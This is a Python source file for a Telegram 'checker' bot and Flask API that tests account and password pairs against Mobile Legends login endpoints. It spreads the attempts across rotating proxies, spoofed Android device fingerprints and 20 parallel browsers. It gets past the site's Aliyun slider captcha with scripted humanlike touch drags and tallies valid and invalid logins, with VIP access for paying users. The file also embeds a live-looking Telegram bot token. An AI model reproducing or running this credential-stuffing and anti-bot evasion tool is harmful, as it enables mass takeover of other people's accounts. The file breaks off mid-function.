#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, re, io, sys, json, time, logging, threading, random, string, datetime, sqlite3
import asyncio, hashlib, uuid, math, queue
from dataclasses import dataclass, field
from concurrent.futures import ThreadPoolExecutor
from collections import deque as _deque
from urllib.parse import urlparse
import requests
from PIL import Image, ImageDraw, ImageFont, ImageFilter
from flask import Flask, request, jsonify

for _stream in (sys.stdout, sys.stderr):
    try: _stream.reconfigure(encoding='utf-8', errors='backslashreplace')
    except Exception: pass

try:
    from cloakbrowser import launch_async
    _HAS_BROWSER = True
except ImportError:
    _HAS_BROWSER = False
    print("[!] cloakbrowser not installed — /check and /bulk will return 502", flush=True)

# ───────────────────────────── CONFIG ─────────────────────────────
BOT_TOKEN    = "8928614424:AAGLn6ICGBsLWaTGhP_xkukJrMBQb5xxTUI"
ADMIN_ID     = 8621676055
ALLOWED_GROUP_ID = "@etoshim"
PORT         = 5556

# Browser-engine config
WARM_SIZE           = int(os.environ.get('WAF_WARM_PAGES', '20'))    # 20 parallel browsers
WARM_REBUILD_USE    = int(os.environ.get('WAF_WARM_REBUILD', '100')) # Restart every 100 checks
WAF_FETCH_TIMEOUT_S = int(os.environ.get('WAF_SOLVE_TIMEOUT', '30'))
FETCH_TIMEOUT_MS    = int(os.environ.get('WAF_FETCH_TIMEOUT_MS', '25000'))
POLL_INTERVAL_S     = float(os.environ.get('WAF_POLL_INTERVAL', '0.05'))
TIMEOUT_WATCHDOG    = int(os.environ.get('WAF_TIMEOUT_WATCHDOG', '15'))
WATCHDOG_COOLDOWN   = float(os.environ.get('WAF_WATCHDOG_COOLDOWN', '30'))
DEAD_BATCH_THRESHOLD= int(os.environ.get('WAF_DEAD_BATCH', '150'))
DEAD_BATCH_WINDOW   = float(os.environ.get('WAF_DEAD_BATCH_WINDOW', '180'))

# Bot concurrency
CONCURRENCY  = max(20, WARM_SIZE)
RPS          = 50.0
LOGIN_TIMEOUT= 60

API          = f"https://api.telegram.org/bot{BOT_TOKEN}"
FILE_API     = f"https://api.telegram.org/file/bot{BOT_TOKEN}"

LOG = logging.getLogger("checkerbot")
logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s: %(message)s")

# ───────────────────────────── FLASK SERVER (PORT 5556) ─────────────────────────────
app = Flask(__name__)
LOGIN_TASKS = {}
LOGIN_TASKS_LOCK = threading.Lock()

@app.route('/')
def home():
    return "Bot API and Engine are running on port 5556!", 200

@app.route('/api/status')
def api_status():
    return jsonify({
        'ok': True, 
        'warm_size': WARM_SIZE, 
        'concurrency': CONCURRENCY,
        'proxies_loaded': len(PROXIES)
    })

@app.route('/api/login', methods=['POST'])
def api_login():
    d = request.get_json(force=True) or {}
    if not d.get('account') or not d.get('password'):
        return jsonify({'ok': False, 'error': 'missing_params'}), 400

    account = d['account']
    password = d['password']
    req_proxies = d.get('proxies', None)

    if not req_proxies and PROXIES:
        req_proxies = PROXIES

    task_id = uuid.uuid4().hex
    with LOGIN_TASKS_LOCK:
        LOGIN_TASKS[task_id] = {'status': 'pending', 'result': None}
    
    def _bg_api_login():
        try:
            txt, err = _browser_login(account, password, req_proxies)
            if err:
                res = {'ok': False, 'error': err}
            else:
                res = {'ok': True, 'status_code': 200, 'body': txt}
            with LOGIN_TASKS_LOCK:
                LOGIN_TASKS[task_id] = {'status': 'done', 'result': res}
        except Exception as e:
            with LOGIN_TASKS_LOCK:
                LOGIN_TASKS[task_id] = {'status': 'done', 'result': {'ok': False, 'error': str(e)}}

    threading.Thread(target=_bg_api_login, daemon=True).start()
    return jsonify({'ok': True, 'status': 'pending', 'task_id': task_id})

@app.route('/api/task/<task_id>', methods=['GET'])
def api_task_status(task_id):
    with LOGIN_TASKS_LOCK:
        task = LOGIN_TASKS.get(task_id)
        if not task:
            return jsonify({'ok': False, 'error': 'task_not_found'}), 404
        if task['status'] == 'done':
            res = task['result']
            del LOGIN_TASKS[task_id]
            return jsonify(res)
        return jsonify({'ok': True, 'status': 'pending'})

def run_web_server():
    try:
        app.run(host='0.0.0.0', port=PORT, threaded=True, use_reloader=False)
    except Exception as e:
        LOG.error(f"Web server failed: {e}")

# ───────────────────────────── PROXY LOADING ─────────────────────────────
PROXIES = []
def _load_proxies():
    global PROXIES
    try:
        with open("proxies.txt", "r") as f:
            PROXIES = [line.strip() for line in f if line.strip() and not line.startswith("#")]
        print(f"  \033[93m* Loaded {len(PROXIES)} proxies from proxies.txt\033[0m", flush=True)
    except FileNotFoundError:
        print(f"  \033[91m* proxies.txt not found, running without proxies\033[0m", flush=True)

_load_proxies()

# ───────────────────────────── DATABASE (SQLITE LOCAL) ─────────────────────────────
DB_FILE = "bot_data.db"
_db_lock = threading.Lock()

def init_db():
    try:
        with sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("""CREATE TABLE IF NOT EXISTS users (
                uid INTEGER PRIMARY KEY, username TEXT, vip_expires REAL
            )""")
            conn.commit()
        LOG.info("SQLite Database initialized successfully.")
    except Exception as e:
        LOG.error(f"DB Init Error: {e}")

def db_get_vip(uid):
    try:
        with _db_lock, sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("SELECT vip_expires FROM users WHERE uid = ?", (uid,))
            row = c.fetchone()
            if row and row[0]: return float(row[0])
    except Exception: pass
    return 0

def db_set_vip(uid, hours, username=""):
    try:
        expire_time = time.time() + (hours * 3600)
        with _db_lock, sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("""
                INSERT INTO users (uid, username, vip_expires) VALUES (?, ?, ?)
                ON CONFLICT (uid) DO UPDATE SET vip_expires = ?, username = ?
            """, (uid, username, expire_time, expire_time, username))
            conn.commit()
        return True
    except Exception as e:
        LOG.error(f"DB Save VIP Error: {e}")
    return False

def db_update_user(uid, username):
    try:
        with _db_lock, sqlite3.connect(DB_FILE) as conn:
            c = conn.cursor()
            c.execute("""
                INSERT INTO users (uid, username) VALUES (?, ?)
                ON CONFLICT (uid) DO UPDATE SET username = ?
            """, (uid, username, username))
            conn.commit()
    except Exception: pass

init_db()

# ───────────────────────────── STATE ─────────────────────────────
_cooldowns      = {}
_cooldown_lock  = threading.Lock()
CHECK_COOLDOWN_SEC = 15
BULK_COOLDOWN_SEC  = 300

active_maths    = {}
active_captchas = {}
awaiting_proxies = {}
_games_lock     = threading.Lock()
_jobs           = {}
_jobs_lock      = threading.Lock()
_bot_username   = "Bot"

def is_vip(uid): return time.time() < db_get_vip(uid)
def can_check(uid): return uid == ADMIN_ID or is_vip(uid)

def check_cooldown(uid, scope="check"):
    if uid == ADMIN_ID: return 0
    limit = BULK_COOLDOWN_SEC if scope == "bulk" else CHECK_COOLDOWN_SEC
    key   = (scope, uid)
    with _cooldown_lock:
        last = _cooldowns.get(key, 0)
        now  = time.time()
        if now - last < limit: return limit - (now - last)
        _cooldowns[key] = now
        return 0

# ───────────────────────────── TELEGRAM API ─────────────────────────────
def api(method, **params):
    try:
        r = requests.post(f"{API}/{method}", json=params, timeout=40)
        res = r.json()
        if not res.get("ok") and res.get("error_code") == 429:
            time.sleep(res.get("parameters", {}).get("retry_after", 3))
            return api(method, **params)
        return res
    except Exception as e:
        LOG.warning("api %s: %s", method, e)
        return {"ok": False}

def send(chat_id, text, reply_to=None):
    p = {"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    if reply_to: p["reply_to_message_id"] = reply_to
    return api("sendMessage", **p)

def edit(chat_id, message_id, text):
    return api("editMessageText", chat_id=chat_id, message_id=message_id,
               text=text, parse_mode="HTML", disable_web_page_preview=True)

def edit_caption(chat_id, message_id, caption):
    return api("editMessageCaption", chat_id=chat_id, message_id=message_id,
               caption=caption, parse_mode="HTML")

def send_photo(chat_id, photo_bytes, caption="", reply_to=None):
    files = {"photo": ("image.png", photo_bytes, "image/png")}
    data = {"chat_id": chat_id, "caption": caption, "parse_mode": "HTML"}
    if reply_to: data["reply_to_message_id"] = reply_to
    try:
        r = requests.post(f"{API}/sendPhoto", data=data, files=files, timeout=30)
        res = r.json()
        if not res.get("ok") and res.get("error_code") == 429:
            time.sleep(res.get("parameters", {}).get("retry_after", 3))
            return send_photo(chat_id, photo_bytes, caption, reply_to)
        return res
    except Exception as e:
        LOG.warning("send_photo: %s", e)
        return {"ok": False}

def send_doc(chat_id, filename, data: bytes, caption=None):
    try:
        files = {"document": (filename, io.BytesIO(data))}
        form  = {"chat_id": str(chat_id)}
        if caption: form["caption"] = caption
        r = requests.post(f"{API}/sendDocument", data=form, files=files, timeout=120)
        return r.json()
    except Exception as e:
        LOG.warning("send_doc: %s", e)
        return {"ok": False}

# ───────────────────────────── IMAGE GEN ─────────────────────────────
def get_font(size):
    paths = [
        "/system/fonts/Roboto-Regular.ttf",
        "/system/fonts/DroidSans.ttf",
        "/data/data/com.termux/files/usr/share/fonts/TTF/DejaVuSans.ttf",
        "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",
        "arial.ttf"
    ]
    for p in paths:
        if os.path.exists(p):
            try: return ImageFont.truetype(p, size)
            except Exception: pass
    return ImageFont.load_default()

def gen_math_image(text):
    W, H = 600, 150
    img = Image.new("RGB", (W, H), (15, 15, 20))
    draw = ImageDraw.Draw(img)
    font = get_font(60)
    for _ in range(8):
        draw.line((random.randint(0, W), random.randint(0, H), random.randint(0, W), random.randint(0, H)),
                  fill=(random.randint(50, 150), random.randint(0, 100), random.randint(100, 255)), width=2)
    bbox = draw.textbbox((0, 0), text, font=font)
    tw, th = bbox[2] - bbox[0], bbox[3] - bbox[1]
    x, y = (W - tw) // 2, (H - th) // 2 - 5
    
    draw.text((x-2, y-2), text, font=font, fill=(0, 255, 255))
    draw.text((x, y), text, font=font, fill=(255, 255, 255))
    
    buf = io.BytesIO(); img.save(buf, format="PNG"); buf.seek(0)
    return buf

def gen_captcha_image(text):
    W, H = 320, 120
    bg = (random.randint(200, 240), random.randint(200, 240), random.randint(200, 240))
    img = Image.new("RGB", (W, H), bg)
    draw = ImageDraw.Draw(img)
    font = get_font(50)
    
    for i, char in enumerate(text):
        char_img = Image.new("RGBA", (80, 80), (0, 0, 0, 0))
        char_draw = ImageDraw.Draw(char_img)
        color = (random.randint(0, 100), random.randint(0, 100), random.randint(0, 100))
        
        c_bbox = char_draw.textbbox((0, 0), char, font=font)
        cw, ch = c_bbox[2] - c_bbox[0], c_bbox[3] - c_bbox[1]
        char_draw.text(((80-cw)//2, (80-ch)//2 - 5), char, font=font, fill=color)
        
        char_img = char_img.rotate(random.randint(-30, 30), expand=1, resample=Image.BICUBIC)
        img.paste(char_img, (10 + i*60, 15), char_img)

    for _ in range(10):
        draw.line((random.randint(0, W), random.randint(0, H), random.randint(0, W), random.randint(0, H)),
                  fill=(random.randint(0, 150), random.randint(0, 150), random.randint(0, 150)), width=2)
                  
    for _ in range(500):
        draw.point((random.randint(0, W), random.randint(0, H)), fill=(0, 0, 0))

    img = img.filter(ImageFilter.SMOOTH)
    buf = io.BytesIO(); img.save(buf, format="PNG"); buf.seek(0)
    return buf

# ═══════════════════════════════════════════════════════════════════════
#  BROWSER ENGINE
# ═══════════════════════════════════════════════════════════════════════
LOGIN_URL  = 'https://accountmtapi.mobilelegends.com'
LOGIN_PAGE = 'https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail'

DEVICES = [
    {'model':'SM-A055F','build':'AP3A.240905.015.A2','ver':'15','imp':'chrome','cv':'131.0.6778.200','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'SM-A155F','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'128.0.6613.146','brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'SM-G990B','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'126.0.6478.188','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'Pixel 7', 'build':'AP2A.240905.003',   'ver':'14','imp':'chrome','cv':'130.0.6723.116','brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'Pixel 8', 'build':'AP3A.241005.015',   'ver':'15','imp':'chrome','cv':'131.0.6778.135','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
]

def _make_ua(dev):
    return (f"Mozilla/5.0 (Linux; Android {dev['ver']}; {dev['model']} "
            f"Build/{dev['build']}; wv) AppleWebKit/537.36 (KHTML, like Gecko) "
            f"Version/4.0 Chrome/{dev['cv']} Mobile Safari/537.36;UniWebView;mtakit")

def _make_sec_headers(dev):
    return {
        'Sec-Ch-Ua': f'{dev["brand"]}', 'Sec-Ch-Ua-Mobile': '?1', 'Sec-Ch-Ua-Platform': '"Android"',
        'Sec-Ch-Ua-Full-Version': dev['cv'], 'Sec-Ch-Ua-Model': f'"{dev["model"]}"',
        'Sec-Ch-Ua-Platform-Version': f'"{dev["ver"]}.0.0"',
    }

FETCH_HEADERS = {
    "Content-Type": "application/json", "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends", "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.mobilelegends.com",
}

def _waf_sign(op, p):
    p = dict(p); p["country"] = ""
    l = "".join(f"{k}={p[k]}&" for k in sorted(p) if p[k] is not None and k not in ("only_check", "sms_type"))
    return hashlib.md5((l + f"op={op}").encode()).hexdigest()

def _body3(account, pwd, email_code=None):
    p = {"account": account, "md5pwd": hashlib.md5(pwd.encode()).hexdigest()}
    if email_code: p["email_code"] = str(email_code)
    return json.dumps({
        "op": "new_login_pwd", "sign": _waf_sign("new_login_pwd", p),
        "params": dict(p, country=""), "lang": "en",
    }, separators=(",", ":"))

def _classify(t):
    t = str(t).lstrip()
    if t.startswith("{"): return "JSON"
    if "potential threats to the server" in t or "<title>405</title>" in t: return "BLOCKED"
    if "AliyunCaptcha" in t or "sceneId" in t: return "SLIDER"
    if "renderData" in t: return "COMPUTE"
    low = t.lower()
    if "<title>403" in low or "access denied" in low: return "BLOCKED403"
    if "too many" in low or "rate limit" in low or "\u9891\u7e41" in t: return "RATELIMIT"
    if "<html" in low or "<!doctype" in low: return "HTML"
    return "LAIN"

def _norm_proxy(p):
    if not p: return None
    return p if p.startswith(("http://", "https://", "socks5://")) else f"http://{p}"

def _get_playwright_proxy(req_proxies=None):
    if not req_proxies: return None
    p = _norm_proxy(random.choice(req_proxies))
    try:
        u = urlparse(p)
        cfg = {"server": f"{u.scheme}://{u.hostname}:{u.port}"}
        if u.username: cfg["username"] = u.username
        if u.password: cfg["password"] = u.password
        return cfg
    except Exception: return None

_consecutive_timeouts = 0
_timeout_lock = threading.Lock()
_last_watchdog_reset = 0.0
_dead_streak = 0
_dead_ok_since_reset = 0
_dead_first_ts = 0.0
_dead_lock = threading.Lock()

def _record_timeout():
    global _consecutive_timeouts, _last_watchdog_reset
    with _timeout_lock:
        _consecutive_timeouts += 1
        streak = _consecutive_timeouts
        now = time.time()
        if streak < TIMEOUT_WATCHDOG: return False
        if now - _last_watchdog_reset < WATCHDOG_COOLDOWN: return False
        _last_watchdog_reset = now
        _consecutive_timeouts = 0
    print(f"  \033[93m* WATCHDOG: {streak} timeouts * resetting warm pool\033[0m", flush=True)
    _watchdog_reset_pool()
    return True

def _record_alive():
    global _consecutive_timeouts
    with _timeout_lock: _consecutive_timeouts = 0

def _record_login_verdict(kind):
    global _dead_streak, _dead_ok_since_reset, _dead_first_ts
    now = time.time()
    with _dead_lock:
        if kind == "valid":
            _dead_ok_since_reset += 1; _dead_streak = 0; _dead_first_ts = 0.0; return
        if kind != "invalid": return
        _dead_streak += 1
        if _dead_first_ts == 0.0: _dead_first_ts = now
        streak = _dead_streak; ok = _dead_ok_since_reset; span = now - _dead_first_ts
    if ok > 0 or streak < DEAD_BATCH_THRESHOLD or span > DEAD_BATCH_WINDOW: return
    with _dead_lock:
        if _dead_ok_since_reset > 0: return
        _dead_streak = 0; _dead_first_ts = 0.0
    print(f"  \033[91m* DEAD BATCH: {streak} INVALID in {span:.0f}s\033[0m", flush=True)
    _watchdog_reset_pool()

_waf_browser      = None
_waf_browser_lock = threading.Lock()
_waf_loop         = None
_waf_loop_ready   = threading.Event()
_warm_queue       = None
_warm_init        = None
_warm_browser     = None

def _ensure_waf_loop():
    global _waf_loop
    with _waf_browser_lock:
        if _waf_loop is not None: return _waf_loop
        _waf_loop = asyncio.new_event_loop()
        def _run():
            asyncio.set_event_loop(_waf_loop)
            _waf_loop_ready.set()
            while True:
                try: _waf_loop.run_forever(); break
                except Exception as e:
                    print(f"  \033[91m* WAF loop crashed: {e}. Restarting in 1s...\033[0m", flush=True)
                    time.sleep(1)
        threading.Thread(target=_run, daemon=True, name="waf-loop").start()
        _waf_loop_ready.wait(timeout=5)
        return _waf_loop

async def _get_waf_browser():
    global _waf_browser
    if _waf_browser is not None:
        try:
            if not _waf_browser.is_connected(): _waf_browser = None
        except Exception: _waf_browser = None
    if _waf_browser is None:
        # If running on Linux without a display, change to headless=True
        _waf_browser = await launch_async(headless=False, humanize=True)
    return _waf_browser

async def _make_warm_page(browser, wid=0, req_proxies=None):
    proxy = _get_playwright_proxy(req_proxies)
    ctx = await browser.new_context(has_touch=True, proxy=proxy)
    page = await ctx.new_page()
    page.set_default_timeout(25000)
    try: await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=30000)
    except Exception as e: print(f"  DBG w{wid} goto failed: {str(e)[:120]}", flush=True)
    try:
        await page.wait_for_selector("#aliyunCaptcha-sliding-slider", timeout=4000)
        ok, _ = await _solve_waf_in_page(page, ctx, wid)
        if ok: await asyncio.sleep(0.5)
    except Exception: pass
    for _ in range(20):
        try:
            has_waf = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if not has_waf: break
        except Exception: break
        await asyncio.sleep(0.3)
    return (ctx, page, wid, 0)

async def _init_warm_pool():
    global _warm_queue, _warm_browser, _warm_init
    if _warm_queue is not None: return
    _warm_browser = await _get_waf_browser()
    _warm_queue = asyncio.Queue()
    _warm_init = asyncio.Event()
    async def _prime():
        for wid in range(WARM_SIZE):
            try:
                item = await _make_warm_page(_warm_browser, wid)
                _warm_queue.put_nowait(item)
            except Exception as e:
                print(f"  \033[91m* warm prime err w{wid}: {e}\033[0m", flush=True)
        _warm_init.set()
        print(f"  \033[92m* Warm pool ready ({WARM_SIZE} pages)\033[0m", flush=True)
    asyncio.ensure_future(_prime())

async def _acquire_warm(req_proxies=None):
    if req_proxies:
        browser = _warm_browser or await _get_waf_browser()
        return await _make_warm_page(browser, 0, req_proxies)
    if _warm_queue is None: await _init_warm_pool()
    try: await asyncio.wait_for(_warm_init.wait(), timeout=30)
    except asyncio.TimeoutError: pass
    try: return await asyncio.wait_for(_warm_queue.get(), timeout=30)
    except asyncio.TimeoutError:
        browser = _warm_browser or await _get_waf_browser()
        return await _make_warm_page(browser, 0)

async def _rearm(ctx, page, wid, uses, req_proxies=None):
    try:
        if uses + 1 >= WARM_REBUILD_USE or req_proxies:
            try: await ctx.close()
            except Exception: pass
            if req_proxies: return
            browser = _warm_browser or await _get_waf_browser()
            _warm_queue.put_nowait(await _make_warm_page(browser, wid))
            return
        await page.goto("about:blank", wait_until="commit", timeout=8000)
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=20000)
        try:
            has_slider = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if has_slider:
                ok, _ = await _solve_waf_in_page(page, ctx, wid)
                if ok: await asyncio.sleep(0.5)
        except Exception: pass
        for _ in range(20):
            try:
                still = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                if not still: break
            except Exception: break
            await asyncio.sleep(0.3)
        _warm_queue.put_nowait((ctx, page, wid, uses + 1))
    except Exception:
        try: await ctx.close()
        except Exception: pass
        if req_proxies: return
        try:
            browser = _warm_browser or await _get_waf_browser()
            _warm_queue.put_nowait(await _make_warm_page(browser, wid))
        except Exception: pass

def _spawn_rearm(ctx, page, wid, uses, req_proxies=None):
    asyncio.ensure_future(_rearm(ctx, page, wid, uses, req_proxies))

def _watchdog_reset_pool():
    global _warm_queue, _warm_init
    loop = _ensure_waf_loop()
    async def _reset():
        global _warm_queue, _warm_init
        if _warm_queue is not None:
            while not _warm_queue.empty():
                try:
                    item = _warm_queue.get_nowait()
                    if item and item[0]:
                        try: await item[0].close()
                        except Exception: pass
                except Exception: break
        _warm_queue = None
        _warm_init = None
        try: await _init_warm_pool()
        except Exception as e:
            print(f"  \033[91m* watchdog reset pool err: {e}\033[0m", flush=True)
    try: asyncio.run_coroutine_threadsafe(_reset(), loop)
    except Exception: pass

async def _collect_cookies(ctx):
    cookies = {}
    try:
        for ck in await ctx.cookies(): cookies[ck['name']] = ck['value']
    except Exception: pass
    return cookies

async def _dispatch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6, "force": 1, "id": 1}]
    try: await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})
    except Exception: pass

async def _human_drag(ctx, page, sx, sy, dist):
    try:
        cdp = await ctx.new_cdp_session(page)
        R = lambda a, b: a + random.random() * (b - a)
        pts = []
        x = 0.0
        acc_end = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > acc_end: x = acc_end; break
            pts.append({"x": x, "d": R(6, 12)})
        nf = 4 + int(random.random() * 3)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if step < 4 or x + step >= dist - 1: break
            x += step
            pts.append({"x": x, "d": R(2, 5)})
        pts.append({"x": dist + R(1.5, 3), "d": R(6, 11)})
        pts.append({"x": dist + R(-1, 1),   "d": R(5, 9)})
        pts.append({"x": dist,              "d": R(3, 6)})
        await _dispatch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(8, 15) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _dispatch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _dispatch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception: return False

async def _solve_waf_in_page(page, ctx, wid=0):
    try: present = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception: present = False
    if not present: return True, "no_slider"

    try: await page.wait_for_function(
        "()=>{const s=document.getElementById('aliyunCaptcha-sliding-slider');"
        "if(!s) return false;const r=s.getBoundingClientRect();"
        "return r.width>10 && r.height>10;}", timeout=5000)
    except Exception: return False, "slider_not_ready"

    box = await page.evaluate(r"""()=>{
        const s=document.getElementById('aliyunCaptcha-sliding-slider');
        if(!s) return null;
        const r=s.getBoundingClientRect();
        const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
        const pr=w?w.getBoundingClientRect():r;
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
    }""")
    if not box: return False, "no_box"

    try: pre_acw = {c["name"] for c in await ctx.cookies() if c["name"].startswith("acw")}
    except Exception: pre_acw = set()

    dist = min(290.0, max(40.0, box.get("mt", 280.0)))
    verify_ok = {"value": False}

    async def on_response(response):
        url = response.url or ""
        if not any(k in url for k in ("verify","slideVerify","captcha","_____tmd_____")): return
        try:
            text = await response.text()
            if ('"VerifyResult":true' in text or '"success":true' in text or '"Success":true' in text):
                verify_ok["value"] = True
        except Exception: pass
    page.on("response", on_response)

    sx = box["x"] + box["w"] / 2
    sy = box["y"] + box["h"] / 2
    dragged = await _human_drag(ctx, page, sx, sy, dist)

    solved, reason = False, ("drag_failed" if not dragged else "slider_still_visible")
    if dragged:
        for _ in range(60):
            if verify_ok["value"]: solved, reason = True, "verify_confirmed"; break
            try: names = {c["name"] for c in await ctx.cookies()}
            except Exception: names = set()
            if {n for n in names if n.startswith("acw")} - pre_acw:
                solved, reason = True, "acw_cookie"; break
            try: still = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            except Exception: still = True
            if not still:
                await asyncio.sleep(0.25)
                try: names = {c["name"] for c in await ctx.cookies()}
                except Exception: names = set()
                if {n for n in names if n.startswith("acw")} - pre_acw:
                    solved, reason = True, "acw_cookie_after_hide"
                else: reason = "hidden_no_cookie"
                break
            await asyncio.sleep(0.08)

    try: page.remove_listener("response", on_response)
    except Exception: pass
    return solved, reason

def _abortable_fetch_js(body, var_name="__loginPromise", abort_var="__loginAbort", timeout_ms=None):
    if timeout_ms is None: timeout_ms = FETCH_TIMEOUT_MS
    return (
        f"(()=>{{"
        f"try{{if(window.{abort_var})window.{abort_var}.abort();}}catch(e){{}}"
        f"const ctl=new AbortController();"
        f"window.{abort_var}=ctl;"
        f"const tm=setTimeout(()=>{{try{{ctl.abort();}}catch(e){{}}}},{timeout_ms});"
        f"window.{var_name}=fetch('{LOGIN_URL}/',{{method:'POST',credentials:'include',"
        f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(body)},signal:ctl.signal}})"
        f".then(r=>r.text())"
        f".catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))"
        f".finally(()=>clearTimeout(tm));"
        f"}})();"
    )

def _abort_js(var_name, abort_var):
    return (f"()=>{{try{{if(window.{abort_var})window.{abort_var}.abort()}}"
            f"catch(e){{}};"
            f"try{{delete window.{var_name}}}catch(e){{}};"
            f"try{{delete window.{abort_var}}}catch(e){{}}}}")

async def _poll_login_attempt(page, ctx, wid, promise_var, abort_var, attempt_idx, max_wait_s):
    started = time.time()
    solved = False
    while time.time() - started < max_wait_s:
        try:
            combined = await page.evaluate("""async(pvar)=>{
                const slider = !!document.getElementById('aliyunCaptcha-sliding-slider');
                if (slider) return {slider:true, res:'__PENDING__'};
                if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 50));
                const res = await Promise.race([window[pvar], t]);
                return {slider:false, res};
            }""", promise_var)
        except Exception:
            combined = {"slider": False, "res": "__PENDING__"}

        if combined.get("res") and combined["res"] != "__PENDING__":
            return combined["res"], solved, "fetch_done"

        if combined.get("slider"):
            ok, _ = await _solve_waf_in_page(page, ctx, wid)
            if ok:
                solved = True
                deadline = time.time() + 8
                while time.time() < deadline:
                    try:
                        c2 = await page.evaluate("""async(pvar)=>{
                            if (!window[pvar]) return {slider:false, res:'__PENDING__'};
                            const t = new Promise(r=>setTimeout(()=>r('__PENDING__'), 100));
                            const res = await Promise.race([window[pvar], t]);
                            return {slider:!!document.getElementById('aliyunCaptcha-sliding-slider'), res};
                        }""", promise_var)
                    except Exception:
                        c2 = {"slider": False, "res": "__PENDING__"}
                    if c2.get("res") and c2["res"] != "__PENDING__":
                        return c2["res"], solved, "post_solve"
                    if c2.get("slider"): break
                    await asyncio.sleep(0.1)
                if time.time() >= deadline:
                    return None, solved, "post_solve_no_resubmit"
            else:
                await asyncio.sleep(0.3)
        await asyncio.sleep(POLL_INTERVAL_S)
    return None, solved, "poll_timeout"

async def _async_browser_login(account, password, req_proxies=None):
    if not _HAS_BROWSER: return None, "browser_not_available"
    try:
        await _get_waf_browser()
        if not req_proxies: await _init_warm_pool()
        ctx, page, wid, uses = await _acquire_warm(req_proxies)
    except Exception as e:
        return None, f"pool_acquire:{type(e).__name__}:{str(e)[:120]}"

    body = _body3(account, password)
    txt = ""
    try:
        for attempt in range(1, 5):
            for _gi in range(15):
                try: has_waf = await page.evaluate("()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                except Exception: has_waf = False
                if not has_waf: break
                ok, _ = await _solve_waf_in_page(page, ctx, wid)
                if ok: await asyncio.sleep(0.4)
                else:  await asyncio.sleep(0.5)

            promise_var = f"__loginPromise{attempt}"
            abort_var   = f"__loginAbort{attempt}"
            fetch_js    = _abortable_fetch_js(body, var_name=promise_var, abort_var=abort_var)

            try:
                await page.evaluate(fetch_js)
            except Exception:
                await asyncio.sleep(0.3); continue

            res, _solved, reason = await _poll_login_attempt(
                page, ctx, wid, promise_var, abort_var,
                attempt_idx=attempt, max_wait_s=max(15, WAF_FETCH_TIMEOUT_S - 5),
            )
            if res: txt = res; break
            try: await page.evaluate(_abort_js(promise_var, abort_var))
            except Exception: pass
            if reason in ("post_solve_no_resubmit", "poll_timeout"):
                await asyncio.sleep(0.2); continue
            else: break

        for attempt in range(1, 5):
            try: await page.evaluate(_abort_js(f"__loginPromise{attempt}", f"__loginAbort{attempt}"))
            except Exception: pass

        _spawn_rearm(ctx, page, wid, uses, req_proxies)

        if not txt: return None, "timeout_poll"
        if txt.startswith("FETCH_ERR"): return None, txt
        return txt, None
    except Exception as e:
        try: _spawn_rearm(ctx, page, wid, uses, req_proxies)
        except Exception: pass
        return None, f"browser_error:{type(e).__name__}:{str(e)[:120]}"

def _browser_login(account, password, req_proxies=None):
    if not _HAS_BROWSER: return None, "browser_not_available"
    loop = _ensure_waf_loop()
    fut  = asyncio.run_coroutine_threadsafe(_async_browser_login(account, password, req_proxies), loop)
    try: return fut.result(timeout=LOGIN_TIMEOUT)
    except Exception as e: return None, f"timeout_or_error:{e}"

class Backend:
    def login(self, acct, pwd, proxy=None):
        req_proxies = [proxy] if proxy else None
        txt, err = _browser_login(acct, pwd, req_proxies)
        if err:
            _record_timeout()
            return {"status": 0, "text": json.dumps({"ok": False, "error": err})}
        _record_alive()
        if not txt:
            return {"status": 0, "text": json.dumps({"ok": False, "error": "empty_response"})}
        return {"status": 200, "text": txt}

    def verdict(self, kind):
        _record_login_verdict(kind)

backend = Backend()

def parse_proxies(text):
    proxies = []
    for line in (text or "").splitlines():
        p = line.strip()
